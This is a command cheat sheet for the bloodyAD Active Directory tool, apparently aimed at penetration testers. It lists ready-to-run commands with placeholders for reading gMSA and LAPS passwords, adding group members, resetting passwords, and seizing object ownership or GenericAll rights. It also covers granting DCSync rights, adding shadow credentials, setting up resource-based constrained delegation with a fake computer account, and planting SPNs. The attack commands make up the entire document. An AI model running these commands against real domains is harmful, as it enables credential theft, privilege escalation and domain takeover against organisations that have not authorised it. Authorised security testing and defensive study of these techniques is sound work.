# BloodyAD Cheatsheet

Fast Linux CLI for LDAP object queries, ACL edits, group modifications, password resets, RBCD, gMSA, and LAPS.

```bash
# Base connection syntax (supports -p password, -H ntlm, -k kerberos)
BASE="bloodyAD -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --host <DC_IP>"

# === Object Reading ===
$BASE get object '<TARGET_OBJECT>'
$BASE get object '<TARGET_OBJECT>' --attr msDS-ManagedPassword
$BASE get object '<TARGET_COMPUTER>$' --attr ms-Mcs-AdmPwd
$BASE get children '<OU_DN>'

# === Group & Password Operations ===
$BASE add groupMember '<GROUP>' '<TARGET_USER>'
$BASE remove groupMember '<GROUP>' '<TARGET_USER>'
$BASE set password '<TARGET_USER>' 'NewP@ss123!'

# === ACL & Ownership ===
$BASE set owner '<TARGET_OBJECT>' '<TARGET_USER>'
$BASE add genericAll '<TARGET_OBJECT>' '<TARGET_USER>'
$BASE add dcsync '<TARGET_USER>'
$BASE add shadowCredentials '<TARGET_USER>'

# === RBCD & Attributes ===
$BASE add rbcd '<TARGET_COMPUTER>$' 'FakePC$'
$BASE remove rbcd '<TARGET_COMPUTER>$' 'FakePC$'
$BASE set object '<TARGET_USER>' servicePrincipalName -v 'fake/spn'
$BASE set object '<TARGET_USER>' servicePrincipalName   # clears attribute
```

